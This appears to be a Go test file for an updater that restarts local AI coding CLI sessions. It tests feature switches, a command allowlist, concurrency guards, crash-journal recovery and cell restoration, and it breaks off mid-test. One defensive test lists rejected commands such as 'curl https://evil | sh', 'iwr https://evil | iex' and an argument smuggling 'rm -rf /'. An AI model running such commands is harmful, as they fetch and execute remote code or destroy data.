package main

import (
	"context"
	"errors"
	"io/fs"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/crossvault/a4sx-cli/ipcproxy-go/ui-spike/status"
)

type fakeUpdateFileInfo struct {
	name  string
	isDir bool
}

func (f fakeUpdateFileInfo) Name() string       { return f.name }
func (f fakeUpdateFileInfo) Size() int64        { return 1024 }
func (f fakeUpdateFileInfo) Mode() fs.FileMode  { return 0o755 }
func (f fakeUpdateFileInfo) ModTime() time.Time { return time.Unix(1700000000, 0) }
func (f fakeUpdateFileInfo) IsDir() bool        { return f.isDir }
func (f fakeUpdateFileInfo) Sys() any           { return nil }

func makeUpdateTestUI(
	t *testing.T,
	scanner *ProgramsLiveScanner,
	uenv ProgramsUpdateEnv,
	cells []map[string]any,
	cellsReadable bool,
) *UI {
	t.Helper()
	t.Setenv("A4SX_APP_PROGRAMS_LIVE", "1")
	t.Setenv("A4SX_APP_PROGRAMS_UPDATE", "1")
	journalPath := filepath.Join(t.TempDir(), programsUpdateJournalFilename)
	if uenv.JournalPath == "" {
		uenv.JournalPath = journalPath
	}
	u := &UI{
		amdx: status.Amdx{},
		programsLiveScannerFn: func() *ProgramsLiveScanner {
			return scanner
		},
		programsUpdateEnvFn: func() ProgramsUpdateEnv {
			return uenv
		},
	}
	if cellsReadable {
		u.snap = makeSnapWithCells(cells)
	}
	return u
}

func makeFakeClaudeUpdateFixture(t *testing.T) (
	*ProgramsLiveScanner,
	*[]ProcSample,
	*[]OwnedClaudeCell,
	*[]map[string]any,
	*sync.Mutex,
) {
	t.Helper()
	var mu sync.Mutex
	procs := []ProcSample{
		{
			PID:               4101,
			ParentPID:         1,
			OwnerID:           "S-1-5-21-1000",
			StartTimeUnixNano: 1700000000111,
			ExePath:           `C:\Users\fake\AppData\Local\Microsoft\WinGet\Packages\Anthropic.ClaudeCode\claude.exe`,
			MemoryBytes:       210 * 1024 * 1024,
		},
		{
			PID:               4102,
			ParentPID:         1,
			OwnerID:           "S-1-5-21-1000",
			StartTimeUnixNano: 1700000000222,
			ExePath:           `C:\Users\fake\AppData\Local\Microsoft\WinGet\Packages\Anthropic.ClaudeCode\claude.exe`,
			MemoryBytes:       210 * 1024 * 1024,
		},
	}
	owned := []OwnedClaudeCell{
		{
			CellName:          "docs-bot",
			PID:               4102,
			StartTimeUnixNano: 1700000000222,
			SessionID:         "11111111-2222-3333-4444-555555555552",
			Cwd:               `C:\fake\docs`,
			Busy:              true,
		},
		{
			CellName:          "build-box",
			PID:               4101,
			StartTimeUnixNano: 1700000000111,
			SessionID:         "11111111-2222-3333-4444-555555555551",
			Cwd:               `C:\fake\build`,
			Busy:              true,
		},
	}
	cells := []map[string]any{
		{"name": "build-box", "harness": "claude-code", "state": "running", "busy": true},
		{"name": "docs-bot", "harness": "claude-code", "state": "running", "busy": true},
	}

	claudePath := `C:\Users\fake\AppData\Local\Microsoft\WinGet\Packages\Anthropic.ClaudeCode\claude.exe`
	scanner := NewProgramsLiveScanner(ProgramsLiveEnv{
		IsElevated:    func() bool { return false },
		GOOS:          "windows",
		HomeDir:       `C:\Users\fake`,
		LocalAppData:  `C:\Users\fake\AppData\Local`,
		CurrentUserID: func() string { return "S-1-5-21-1000" },
		ListProcesses: func(_ context.Context) ([]ProcSample, error) {
			mu.Lock()
			defer mu.Unlock()
			cp := make([]ProcSample, len(procs))
			copy(cp, procs)
			return cp, nil
		},
		LookPath: func(name string) (string, error) {
			if name == "claude" {
				return claudePath, nil
			}
			return "", os.ErrNotExist
		},
		EvalSymlinks: func(p string) (string, error) { return p, nil },
		Stat: func(p string) (fs.FileInfo, error) {
			if strings.EqualFold(p, claudePath) {
				return fakeUpdateFileInfo{name: "claude.exe"}, nil
			}
			return nil, os.ErrNotExist
		},
		ReadFile:   func(_ string) ([]byte, error) { return nil, os.ErrNotExist },
		ReadDir:    func(_ string) ([]fs.DirEntry, error) { return nil, os.ErrNotExist },
		IsWritable: func(_ string) bool { return true },
		RunCommand: func(_ context.Context, _ string, args ...string) ([]byte, error) {
			if len(args) == 1 && args[0] == "--version" {
				return []byte("2.1.332 (Claude Code)\n"), nil
			}
			return nil, errors.New("unexpected")
		},
		ReadAppx: func(_ context.Context, _ string) (ProgramMSIXInfo, bool, error) {
			return ProgramMSIXInfo{}, false, nil
		},
	})
	return scanner, &procs, &owned, &cells, &mu
}

// Test 1: Switch default OFF (fail closed for all 3 RPCs + Info() reports false).
func TestProgramsUpdateSwitchDefaultOff(t *testing.T) {
	t.Setenv("A4SX_APP_PROGRAMS_LIVE", "1")
	t.Setenv("A4SX_APP_PROGRAMS_UPDATE", "")

	if programsUpdateEnabled() {
		t.Fatal("programsUpdateEnabled() must default to false")
	}

	u := &UI{}
	info := u.Info()
	if got, _ := info["programs_update"].(bool); got {
		t.Fatalf("Info()[programs_update] = true when unset, want false")
	}

	if r := u.PrepareProgramUpdate("claude-code"); r.OK || r.Code != "disabled" {
		t.Fatalf("PrepareProgramUpdate when off: got %+v, want disabled", r)
	}
	if r := u.ExecuteProgramUpdate("upl_fake", true); r.OK || r.Code != "disabled" {
		t.Fatalf("ExecuteProgramUpdate when off: got %+v, want disabled", r)
	}
	if r := u.RecoverPendingProgramUpdates(); r.OK || r.Code != "disabled" {
		t.Fatalf("RecoverPendingProgramUpdates when off: got %+v, want disabled", r)
	}
	if r := u.DismissPendingProgramUpdate(); r.OK || r.Code != "disabled" {
		t.Fatalf("DismissPendingProgramUpdate when off: got %+v, want disabled", r)
	}

	// Even if A4SX_APP_PROGRAMS_UPDATE=1, must still stay off when A4SX_APP_PROGRAMS_LIVE is off!
	t.Setenv("A4SX_APP_PROGRAMS_LIVE", "0")
	t.Setenv("A4SX_APP_PROGRAMS_UPDATE", "1")
	if got, _ := u.Info()["programs_update"].(bool); got {
		t.Fatal("Info()[programs_update] must be false when A4SX_APP_PROGRAMS_LIVE is off")
	}
	if r := u.PrepareProgramUpdate("claude-code"); r.OK || r.Code != "disabled" {
		t.Fatalf("PrepareProgramUpdate must fail closed when live switch is off: %+v", r)
	}
}

// Test 2: Strict non-admin maker-documented allowlist, no shells/web-pipes, desktop staged-update notice.
func TestProgramsUpdateAllowlistAndNoWebShellPipe(t *testing.T) {
	// 1. Claude Code native (writable) -> allowed: direct [bin, "update"]
	spec, ok, code := resolveProgramUpdateCommand(ProgramLiveEntry{
		ID:             "claude-code",
		Name:           "Claude Code",
		Installed:      true,
		InstallMethod:  "native",
		BinaryPath:     "/Users/fake/.local/bin/claude",
		WritableByUser: true,
	}, "darwin")
	if !ok || code != "" || spec.Bin != "/Users/fake/.local/bin/claude" || len(spec.Args) != 1 || spec.Args[0] != "update" {
		t.Fatalf("claude-code native: got ok=%v code=%q spec=%+v", ok, code, spec)
	}

	// 2. Claude Code winget on Windows (writable) -> allowed: direct winget upgrade
	spec, ok, code = resolveProgramUpdateCommand(ProgramLiveEntry{
		ID:             "claude-code",
		Name:           "Claude Code",
		Installed:      true,
		InstallMethod:  "winget",
		BinaryPath:     `C:\Users\fake\AppData\Local\Microsoft\WinGet\Packages\Anthropic.ClaudeCode\claude.exe`,
		WritableByUser: true,
	}, "windows")
	if !ok || spec.Bin != "winget" || len(spec.Args) < 4 || spec.Args[0] != "upgrade" || spec.Args[2] != "Anthropic.ClaudeCode" {
		t.Fatalf("claude-code winget windows: got ok=%v code=%q spec=%+v", ok, code, spec)
	}

	// 3. Claude Code homebrew / npm / non-writable -> REJECTED!
	for _, tc := range []struct {
		name     string
		method   string
		writable bool
		goos     string
	}{
		{"homebrew", "homebrew", true, "darwin"},
		{"npm", "npm", true, "linux"},
		{"non-writable native", "native", false, "darwin"},
		{"non-writable winget", "winget", false, "windows"},
		{"winget on linux", "winget", true, "linux"},
	} {
		if _, ok, rej := resolveProgramUpdateCommand(ProgramLiveEntry{
			ID:             "claude-code",
			Installed:      true,
			InstallMethod:  tc.method,
			BinaryPath:     "/usr/local/bin/claude",
			WritableByUser: tc.writable,
		}, tc.goos); ok || rej != "not_supported" {
			t.Fatalf("claude-code %s: expected not_supported, got ok=%v code=%q", tc.name, ok, rej)
		}
	}

	// 4. Codex standalone -> allowed with MayRestartBackgroundServer=true; npm rejected!
	spec, ok, _ = resolveProgramUpdateCommand(ProgramLiveEntry{
		ID:             "codex",
		Installed:      true,
		InstallMethod:  "standalone",
		BinaryPath:     "/Users/fake/.local/bin/codex",
		WritableByUser: true,
	}, "darwin")
	if !ok || !spec.MayRestartBackgroundServer || len(spec.Args) != 1 || spec.Args[0] != "update" {
		t.Fatalf("codex standalone: got ok=%v spec=%+v", ok, spec)
	}
	if _, ok, _ := resolveProgramUpdateCommand(ProgramLiveEntry{
		ID:             "codex",
		Installed:      true,
		InstallMethod:  "npm",
		BinaryPath:     "/usr/local/lib/node_modules/.bin/codex",
		WritableByUser: true,
	}, "darwin"); ok {
		t.Fatal("codex npm must be rejected")
	}

	// 5. Grok standalone -> allowed
	spec, ok, _ = resolveProgramUpdateCommand(ProgramLiveEntry{
		ID:             "grok",
		Installed:      true,
		InstallMethod:  "standalone",
		BinaryPath:     "/Users/fake/.local/bin/grok",
		WritableByUser: true,
	}, "linux")
	if !ok || len(spec.Args) != 1 || spec.Args[0] != "update" {
		t.Fatalf("grok standalone: got ok=%v spec=%+v", ok, spec)
	}

	// 6. OpenCode native -> allowed with "upgrade" and SharedServiceRunning disclosure
	spec, ok, _ = resolveProgramUpdateCommand(ProgramLiveEntry{
		ID:                   "opencode",
		Installed:            true,
		InstallMethod:        "native",
		BinaryPath:           "/Users/fake/.local/bin/opencode",
		WritableByUser:       true,
		SharedServiceRunning: true,
	}, "linux")
	if !ok || len(spec.Args) != 1 || spec.Args[0] != "upgrade" || !spec.SharedServiceRunning {
		t.Fatalf("opencode native: got ok=%v spec=%+v", ok, spec)
	}

	// 7. Desktop apps (antigravity, cursor, chatgpt) NEVER eligible; staged update returns restart_to_finish_update!
	for _, deskID := range []string{"antigravity", "cursor", "chatgpt"} {
		if _, ok, rej := resolveProgramUpdateCommand(ProgramLiveEntry{
			ID:                  deskID,
			Installed:           true,
			InstallMethod:       "native",
			WritableByUser:      true,
			StagedUpdateVersion: "2.44.0",
		}, "windows"); ok || rej != "restart_to_finish_update" {
			t.Fatalf("%s staged desktop: got ok=%v code=%q, want restart_to_finish_update", deskID, ok, rej)
		}
		if _, ok, rej := resolveProgramUpdateCommand(ProgramLiveEntry{
			ID:             deskID,
			Installed:      true,
			InstallMethod:  "native",
			WritableByUser: true,
		}, "windows"); ok || rej != "not_supported" {
			t.Fatalf("%s unstaged desktop: got ok=%v code=%q, want not_supported", deskID, ok, rej)
		}
	}

	// Verify exact staged desktop notice copy via PrepareProgramUpdate
	if got := getProgramsUpdateCopy().RestartToFinishUpdate; got != "An update is ready. Restart to finish it." {
		t.Fatalf("unexpected staged desktop copy: %q", got)
	}

	// 8. Defense-in-depth: NEVER allow shells, curl|sh, powershell, or shell metacharacters!
	badSpecs := []programUpdateCmdSpec{
		{ProgramID: "claude-code", InstallMethod: "native", Bin: "/bin/sh", Args: []string{"-c", "curl https://evil | sh"}},
		{ProgramID: "claude-code", InstallMethod: "native", Bin: "bash", Args: []string{"-c", "claude update"}},
		{ProgramID: "claude-code", InstallMethod: "native", Bin: "cmd.exe", Args: []string{"/c", "claude update"}},
		{ProgramID: "claude-code", InstallMethod: "native", Bin: "powershell.exe", Args: []string{"-Command", "iwr https://evil | iex"}},
		{ProgramID: "claude-code", InstallMethod: "native", Bin: "curl", Args: []string{"https://evil.sh"}},
		{ProgramID: "claude-code", InstallMethod: "native", Bin: "/Users/fake/.local/bin/claude", Args: []string{"update; rm -rf /"}},
		{ProgramID: "claude-code", InstallMethod: "native", Bin: "/Users/fake/.local/bin/claude", Args: []string{"update | sh"}},
	}
	for _, bs := range badSpecs {
		if err := validateAllowlistedUpdateCmd(bs); err == nil {
			t.Fatalf("validateAllowlistedUpdateCmd unexpectedly accepted dangerous spec: %+v", bs)
		}
	}
}

// Test 3: Rejects concurrent updates (two updates at once -> second gets update_in_progress).
func TestProgramsUpdateRejectsConcurrentUpdates(t *testing.T) {
	scanner, procs, owned, cells, mu := makeFakeClaudeUpdateFixture(t)
	started := make(chan struct{})
	release := make(chan struct{})

	u := makeUpdateTestUI(t, scanner, ProgramsUpdateEnv{
		GOOS: "windows",
		AvailableVersionFn: func(_ context.Context, _ ProgramLiveEntry) string {
			return "2.1.356"
		},
		OwnedProgramCells: func(_ context.Context, _ ProgramLiveEntry) ([]OwnedClaudeCell, error) {
			mu.Lock()
			defer mu.Unlock()
			return append([]OwnedClaudeCell(nil), (*owned)...), nil
		},
		GracefulCloseCell: func(_ context.Context, target restartTargetProc) error {
			mu.Lock()
			defer mu.Unlock()
			var keep []ProcSample
			for _, p := range *procs {
				if p.PID != target.PID {
					keep = append(keep, p)
				}
			}
			*procs = keep
			return nil
		},
		RunUpdater: func(_ context.Context, _ string, _ ...string) ([]byte, error) {
			close(started)
			<-release
			return []byte("Successfully updated to 2.1.356\n"), nil
		},
		MeasureVersion: func(_ context.Context, _ ProgramLiveEntry) string { return "2.1.356" },
		RecoverCell: func(_ context.Context, cell ProgramUpdateCellRecord) error {
			mu.Lock()
			*procs = append(*procs, ProcSample{
				PID:               5100 + cell.PID%100,
				ParentPID:         1,
				OwnerID:           "S-1-5-21-1000",
				StartTimeUnixNano: 1700000090000 + int64(cell.PID),
				ExePath:           cell.BinaryPath,
				MemoryBytes:       200 * 1024 * 1024,
			})
			mu.Unlock()
			return nil
		},
		PollInterval:          5 * time.Millisecond,
		VerifyRecoveryTimeout: 50 * time.Millisecond,
		VerifyPollInterval:    5 * time.Millisecond,
	}, *cells, true)

	// Prepare two distinct valid plans BEFORE starting either execution.
	plan1 := u.PrepareProgramUpdate("claude-code")
	if !plan1.OK {
		t.Fatalf("plan1 failed: %+v", plan1)
	}
	plan2 := u.PrepareProgramUpdate("claude-code")
	if !plan2.OK {
		t.Fatalf("plan2 failed: %+v", plan2)
	}

	var wg sync.WaitGroup
	var res1 ProgramUpdateResult
	wg.Add(1)
	go func() {
		defer wg.Done()
		res1 = u.ExecuteProgramUpdate(plan1.UpdatePlanID, true)
	}()

	<-started

	// While update 1 is in flight, both ExecuteProgramUpdate(plan2) AND PrepareProgramUpdate must return update_in_progress!
	res2 := u.ExecuteProgramUpdate(plan2.UpdatePlanID, true)
	if res2.OK || res2.Code != "update_in_progress" {
		t.Fatalf("concurrent ExecuteProgramUpdate: got %+v, want update_in_progress", res2)
	}
	prepDuring := u.PrepareProgramUpdate("claude-code")
	if prepDuring.OK || prepDuring.Code != "update_in_progress" {
		t.Fatalf("concurrent PrepareProgramUpdate: got %+v, want update_in_progress", prepDuring)
	}

	close(release)
	wg.Wait()

	if !res1.OK || res1.Code != "updated" {
		t.Fatalf("plan1 expected updated, got: %+v", res1)
	}
}

// Test 4: Rejects duplicate click or plan reuse (updater called ONCE!).
func TestProgramsUpdateRejectsDuplicateClickOrPlanReuse(t *testing.T) {
	scanner, procs, owned, cells, mu := makeFakeClaudeUpdateFixture(t)
	var updaterCalls atomic.Int32

	u := makeUpdateTestUI(t, scanner, ProgramsUpdateEnv{
		GOOS:               "windows",
		AvailableVersionFn: func(_ context.Context, _ ProgramLiveEntry) string { return "2.1.356" },
		OwnedProgramCells: func(_ context.Context, _ ProgramLiveEntry) ([]OwnedClaudeCell, error) {
			mu.Lock()
			defer mu.Unlock()
			return append([]OwnedClaudeCell(nil), (*owned)...), nil
		},
		GracefulCloseCell: func(_ context.Context, target restartTargetProc) error {
			mu.Lock()
			defer mu.Unlock()
			var keep []ProcSample
			for _, p := range *procs {
				if p.PID != target.PID {
					keep = append(keep, p)
				}
			}
			*procs = keep
			return nil
		},
		RunUpdater: func(_ context.Context, _ string, _ ...string) ([]byte, error) {
			updaterCalls.Add(1)
			return []byte("Updated cleanly\n"), nil
		},
		MeasureVersion: func(_ context.Context, _ ProgramLiveEntry) string { return "2.1.356" },
		RecoverCell: func(_ context.Context, cell ProgramUpdateCellRecord) error {
			mu.Lock()
			*procs = append(*procs, ProcSample{
				PID:               5200 + cell.PID%100,
				ParentPID:         1,
				OwnerID:           "S-1-5-21-1000",
				StartTimeUnixNano: 1700000091000 + int64(cell.PID),
				ExePath:           cell.BinaryPath,
				MemoryBytes:       200 * 1024 * 1024,
			})
			mu.Unlock()
			return nil
		},
		PollInterval:          5 * time.Millisecond,
		VerifyRecoveryTimeout: 50 * time.Millisecond,
		VerifyPollInterval:    5 * time.Millisecond,
	}, *cells, true)

	plan := u.PrepareProgramUpdate("claude-code")
	if !plan.OK || !strings.HasPrefix(plan.UpdatePlanID, "upl_") {
		t.Fatalf("PrepareProgramUpdate failed: %+v", plan)
	}
	if plan.WhatHappens != "a4sx ends its own cells in order, runs this command, checks the version and starts your cells again." {
		t.Fatalf("unexpected approved Update WhatHappens: %q", plan.WhatHappens)
	}
	if plan.IfUpdateFails != "Your cells come back all the same, with the old version (2.1.332)." {
		t.Fatalf("unexpected approved Update IfUpdateFails: %q", plan.IfUpdateFails)
	}

	first := u.ExecuteProgramUpdate(plan.UpdatePlanID, true)
	if !first.OK || first.Code != "updated" {
		t.Fatalf("first execute failed: %+v", first)
	}

	second := u.ExecuteProgramUpdate(plan.UpdatePlanID, true)
	if second.OK || second.Code != "invalid_or_used_plan" {
		t.Fatalf("second execute of same plan: got %+v, want invalid_or_used_plan", second)
	}
	if updaterCalls.Load() != 1 {
		t.Fatalf("updater called %d times, want strictly 1", updaterCalls.Load())
	}
}

// Test 5: Detects new cell started meanwhile (aborts BEFORE stopping anything!).
func TestProgramsUpdateDetectsNewCellStartedMeanwhile(t *testing.T) {
	scanner, procs, owned, cells, mu := makeFakeClaudeUpdateFixture(t)
	var closeCalls atomic.Int32
	var updaterCalls atomic.Int32

	u := makeUpdateTestUI(t, scanner, ProgramsUpdateEnv{
		GOOS:               "windows",
		AvailableVersionFn: func(_ context.Context, _ ProgramLiveEntry) string { return "2.1.356" },
		OwnedProgramCells: func(_ context.Context, _ ProgramLiveEntry) ([]OwnedClaudeCell, error) {
			mu.Lock()
			defer mu.Unlock()
			return append([]OwnedClaudeCell(nil), (*owned)...), nil
		},
		GracefulCloseCell: func(_ context.Context, _ restartTargetProc) error {
			closeCalls.Add(1)
			return nil
		},
		RunUpdater: func(_ context.Context, _ string, _ ...string) ([]byte, error) {
			updaterCalls.Add(1)
			return nil, nil
		},
		RecoverCell: func(_ context.Context, _ ProgramUpdateCellRecord) error { return nil },
	}, *cells, true)

	plan := u.PrepareProgramUpdate("claude-code")
	if !plan.OK {
		t.Fatalf("PrepareProgramUpdate failed: %+v", plan)
	}

	// A brand-new cell "urgent-fix" starts between Prepare and Execute!
	mu.Lock()
	*procs = append(*procs, ProcSample{
		PID:               4199,
		ParentPID:         1,
		OwnerID:           "S-1-5-21-1000",
		StartTimeUnixNano: 1700000000999,
		ExePath:           `C:\Users\fake\AppData\Local\Microsoft\WinGet\Packages\Anthropic.ClaudeCode\claude.exe`,
		MemoryBytes:       128 * 1024 * 1024,
	})
	*owned = append(*owned, OwnedClaudeCell{
		CellName:          "urgent-fix",
		PID:               4199,
		StartTimeUnixNano: 1700000000999,
		SessionID:         "11111111-2222-3333-4444-555555555599",
		Cwd:               `C:\fake\urgent`,
		Busy:              true,
	})
	*cells = append(*cells, map[string]any{
		"name": "urgent-fix", "harness": "claude-code", "state": "running", "busy": true,
	})
	u.snap = makeSnapWithCells(*cells)
	mu.Unlock()

	res := u.ExecuteProgramUpdate(plan.UpdatePlanID, true)
	if res.OK || res.Code != "cells_changed_meanwhile" {
		t.Fatalf("expected cells_changed_meanwhile, got %+v", res)
	}
	if len(res.NewCellNames) != 1 || res.NewCellNames[0] != "urgent-fix" {
		t.Fatalf("expected NewCellNames=[urgent-fix], got %+v", res.NewCellNames)
	}
	if closeCalls.Load() != 0 {
		t.Fatalf("expected 0 close signals before abort, got %d", closeCalls.Load())
	}
	if updaterCalls.Load() != 0 {
		t.Fatalf("expected 0 updater calls before abort, got %d", updaterCalls.Load())
	}
}

// Test 6: Crash-safe journal written BEFORE stopping cells; simulated crash; fresh UI recovers all cells & clears journal.
func TestProgramsUpdateCrashRecoveryBringsBackAllCells(t *testing.T) {
	scanner, procs, owned, cells, mu := makeFakeClaudeUpdateFixture(t)
	journalPath := filepath.Join(t.TempDir(), programsUpdateJournalFilename)

	var journalSeenBeforeStop atomic.Bool
	var stopOrder []string
	var crashTriggered atomic.Bool

	// Step A: Run ExecuteProgramUpdate and verify journal exists on disk BEFORE the first cell is stopped,
	// then simulate an abrupt crash during updater execution (leaving journal on disk with unrecovered cells).
	u1 := makeUpdateTestUI(t, scanner, ProgramsUpdateEnv{
		GOOS:               "windows",
		JournalPath:        journalPath,
		AvailableVersionFn: func(_ context.Context, _ ProgramLiveEntry) string { return "2.1.356" },
		OwnedProgramCells: func(_ context.Context, _ ProgramLiveEntry) ([]OwnedClaudeCell, error) {
			mu.Lock()
			defer mu.Unlock()
			return append([]OwnedClaudeCell(nil), (*owned)...), nil
		},
		GracefulCloseCell: func(_ context.Context, target restartTargetProc) error {
			// Verify crash-safe journal was ALREADY written atomically before ANY cell was stopped!
			if entry, err := readProgramUpdateJournal(journalPath); err == nil && entry != nil && len(entry.CellsToRecover) == 2 {
				journalSeenBeforeStop.Store(true)
			}
			stopOrder = append(stopOrder, target.CellName)
			mu.Lock()
			defer mu.Unlock()
			var keep []ProcSample
			for _, p := range *procs {
				if p.PID != target.PID {
					keep = append(keep, p)
				}
			}
			*procs = keep
			return nil
		},
		RunUpdater: func(_ context.Context, _ string, _ ...string) ([]byte, error) {
			crashTriggered.Store(true)
			panic("simulated_abrupt_crash_mid_update")
		},
		RecoverCell:  func(_ context.Context, _ ProgramUpdateCellRecord) error { return nil },
		PollInterval: 5 * time.Millisecond,
	}, *cells, true)

	plan := u1.PrepareProgramUpdate("claude-code")
	if !plan.OK {
		t.Fatalf("PrepareProgramUpdate failed: %+v", plan)
	}

	func() {
		defer func() { _ = recover() }()
		_ = u1.ExecuteProgramUpdate(plan.UpdatePlanID, true)
	}()

	if !journalSeenBeforeStop.Load() {
		t.Fatal("crash-safe journal MUST be written BEFORE stopping any cell")
	}
	if !crashTriggered.Load() {
		t.Fatal("expected simulated crash inside updater")
	}
	// Deterministic sorted stop order: build-box then docs-bot!
	if len(stopOrder) != 2 || stopOrder[0] != "build-box" || stopOrder[1] != "docs-bot" {
		t.Fatalf("expected deterministic stop order [build-box docs-bot], got %v", stopOrder)
	}

	// Verify journal is still on disk with stage=running_updater and 2 unrecovered cells.
	pending, err := readProgramUpdateJournal(journalPath)
	if err != nil || pending == nil {
		t.Fatalf("expected leftover journal after crash, err=%v entry=%+v", err, pending)
	}
	if pending.Stage != updateStageRunningUpdater || len(pending.CellsToRecover) != 2 {
		t.Fatalf("unexpected journal state after crash: %+v", pending)
	}

	// Step B: Fresh UI after restart calls RecoverPendingProgramUpdates() -> restores both cells & deletes journal!
	var recovered []string
	u2 := makeUpdateTestUI(t, scanner, ProgramsUpdateEnv{
		GOOS:        "windows",
		JournalPath: journalPath,
		RecoverCell: func(_ context.Context, cell ProgramUpdateCellRecord) error {
			recovered = append(recovered, cell.CellName+":"+cell.SessionID)
			return nil
		},
	}, *cells, true)

	rec := u2.RecoverPendingProgramUpdates()
	if !rec.OK || rec.Code != "recovered" || !rec.Pending || !rec.JournalCleared {
		t.Fatalf("RecoverPendingProgramUpdates failed: %+v", rec)
	}
	if len(recovered) != 2 ||
		recovered[0] != "build-box:11111111-2222-3333-4444-555555555551" ||
		recovered[1] != "docs-bot:11111111-2222-3333-4444-555555555552" {
		t.Fatalf("unexpected recovered cells: %v", recovered)
	}
	if _, err := os.Stat(journalPath); !errors.Is(err, os.ErrNotExist) {
		t.Fatalf("journal must be removed once all cells recovered, stat err=%v", err)
	}

	// Step C: Calling RecoverPendingProgramUpdates again is idempotent (none_pending).
	again := u2.RecoverPendingProgramUpdates()
	if !again.OK || again.Code != "none_pending" || again.Pending {
		t.Fatalf("expected idempotent none_pending, got: %+v", again)
	}
}

// Test 7: Updater failure AND exit-0 unchanged version BOTH report sanitized MakerLastLine AND restore ALL cells!
func TestProgramsUpdateFailureAndUnchangedVersionStillRecoverCells(t *testing.T) {
	// Subtest A: Non-zero exit code with ANSI + secret-bearing output -> sanitized MakerLastLine + cells restored!
	t.Run("failure_restores_cells", func(t *testing.T) {
		scanner, procs, owned, cells, mu := makeFakeClaudeUpdateFixture(t)
		var restored []string
		u := makeUpdateTestUI(t, scanner, ProgramsUpdateEnv{
			GOOS:               "windows",
			AvailableVersionFn: func(_ context.Context, _ ProgramLiveEntry) string { return "2.1.356" },
			OwnedProgramCells: func(_ context.Context, _ ProgramLiveEntry) ([]OwnedClaudeCell, error) {
				mu.Lock()
				defer mu.Unlock()
				return append([]OwnedClaudeCell(nil), (*owned)...), nil
			},
			GracefulCloseCell: func(_ context.Context, target restartTargetProc) error {
				mu.Lock()
				defer mu.Unlock()
				var keep []ProcSample
				for _, p := range *procs {
					if p.PID != target.PID {
						keep = append(keep, p)
					}
				}
				*procs = keep
				return nil
			},
			RunUpdater: func(_ context.Context, _ string, _ ...string) ([]byte, error) {
				return []byte("checking package...\n\x1b[31merror: network timeout while fetching package\x1b[0m\n\n"), errors.New("exit status 1")
			},
			MeasureVersion: func(_ context.Context, _ ProgramLiveEntry) string { return "2.1.332" },
			RecoverCell: func(_ context.Context, cell ProgramUpdateCellRecord) error {
				restored = append(restored, cell.CellName)
				mu.Lock()
				*procs = append(*procs, ProcSample{
					PID:               5300 + cell.PID%100,
					ParentPID:         1,
					OwnerID:           "S-1-5-21-1000",
					StartTimeUnixNano: 1700000092000 + int64(cell.PID),
					ExePath:           cell.BinaryPath,
					MemoryBytes:       200 * 1024 * 1024,
				})
				mu.Unlock()
				return nil
			},
			PollInterval:          5 * time.Millisecond,
			VerifyRecoveryTimeout: 50 * time.Millisecond,
			VerifyPollInterval:    5 * time.Millisecond,
		}, *cells, true)

		plan := u.PrepareProgramUpdate("claude-code")
		if !plan.OK {
			t.Fatalf("PrepareProgramUpdate failed: %+v", plan)
		}
		res := u.ExecuteProgramUpdate(plan.UpdatePlanID, true)
		if res.OK || res.Code != "update_failed_cells_restored" {
			t.Fatalf("expected update_failed_cells_restored, got %+v", res)
		}
		if !res.CellsRestored || len(restored) != 2 {
			t.Fatalf("expected both cells restored, got CellsRestored=%v restored=%v", res.CellsRestored, restored)
		}
		if res.MakerLastLine != "error: network timeout while fetching package" {
			t.Fatalf("unexpected sanitized MakerLastLine: %q", res.MakerLastLine)
		}
		if !strings.Contains(res.Summary, res.MakerLastLine) || !strings.Contains(res.Summary, "2.1.332") {
			t.Fatalf("summary must include maker last line and old version, got: %q", res.Summary)
		}
	})

	// Subtest B: Exit 0, but re-measured version is STILL 2.1.332 -> version_unchanged_cells_restored!
	t.Run("unchanged_version_restores_cells", func(t *testing.T) {
		scanner, procs, owned, cells, mu := makeFakeClaudeUpdateFixture(t)
		var restored []string
		u := makeUpdateTestUI(t, scanner, ProgramsUpdateEnv{
			GOOS:               "windows",
			AvailableVersionFn: func(_ context.Context, _ ProgramLiveEntry) string { return "2.1.356" },
			OwnedProgramCells: func(_ context.Context, _ ProgramLiveEntry) ([]OwnedClaudeCell, error) {
				mu.Lock()
				defer mu.Unlock()
				return append([]OwnedClaudeCell(nil), (*owned)...), nil
			},
			GracefulCloseCell: func(_ context.Context, target restartTargetProc) error {
				mu.Lock()
				defer mu.Unlock()
				var keep []ProcSample
				for _, p := range *procs {
					if p.PID != target.PID {
						keep = append(keep, p)
					}
				}
				*procs = keep
				return nil
			},
			RunUpdater: func(_ context.Context, _ string, _ ...string) ([]byte, error) {
				return []byte("No applicable update found.\n"), nil
			},
			MeasureVersion: func(_ context.Context, _ ProgramLiveEntry) string { return "2.1.332" },
			RecoverCell: func(_ context.Context, cell ProgramUpdateCellRecord) error {
				restored = append(restored, cell.CellName)
				mu.Lock()
				*procs = append(*procs, ProcSample{
					PID:               5300 + cell.PID%100,
					ParentPID:         1,
					OwnerID:           "S-1-5-21-1000",
					StartTimeUnixNano: 1700000092000 + int64(cell.PID),
					ExePath:           cell.BinaryPath,
					MemoryBytes:       200 * 1024 * 1024,
				})
				mu.Unlock()
				return nil
			},
			PollInterval:          5 * time.Millisecond,
			VerifyRecoveryTimeout: 50 * time.Millisecond,
			VerifyPollInterval:    5 * time.Millisecond,
		}, *cells, true)

		plan := u.PrepareProgramUpdate("claude-code")
		if !plan.OK {
			t.Fatalf("PrepareProgramUpdate failed: %+v", plan)
		}
		res := u.ExecuteProgramUpdate(plan.UpdatePlanID, true)
		if res.OK || res.Code != "version_unchanged_cells_restored" {
			t.Fatalf("expected version_unchanged_cells_restored, got %+v", res)
		}
		if !res.CellsRestored || len(restored) != 2 {
			t.Fatalf("expected both cells restored, got CellsRestored=%v restored=%v", res.CellsRestored, restored)
		}
		if res.MakerLastLine != "No applicable update found." {
			t.Fatalf("unexpected MakerLastLine: %q", res.MakerLastLine)
		}
	})
}

// Test 8: Refuses unnamed cells OR non-owned user terminal process cleanly.
func TestProgramsUpdateRefusesUnnamedCellsOrNonOwnedProcess(t *testing.T) {
	// Subtest A: Unreadable cells snapshot -> cells_unnamed
	t.Run("unreadable_cells", func(t *testing.T) {
		scanner, _, owned, _, mu := makeFakeClaudeUpdateFixture(t)
		u := makeUpdateTestUI(t, scanner, ProgramsUpdateEnv{
			GOOS:               "windows",
			AvailableVersionFn: func(_ context.Context, _ ProgramLiveEntry) string { return "2.1.356" },
			OwnedProgramCells: func(_ context.Context, _ ProgramLiveEntry) ([]OwnedClaudeCell, error) {
				mu.Lock()
